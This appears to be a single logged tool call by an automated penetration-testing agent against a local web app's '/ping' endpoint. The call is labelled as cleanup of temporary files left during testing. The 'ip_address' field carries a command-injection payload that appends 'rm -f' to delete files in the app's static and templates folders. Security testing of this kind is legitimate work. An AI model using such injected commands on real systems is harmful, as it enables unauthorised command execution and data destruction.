# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"清理测试期间写入目标的临时文件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"ip_address":"127.0.0.1; rm -f /app/static/out.txt /app/static/out2.txt /app/templates/out3.txt"},"max-body-size":128,"method":"POST","timeout":15,"url":"http://127.0.0.1:32946/ping"},"identifier":"cleanup_temp_files"}
```

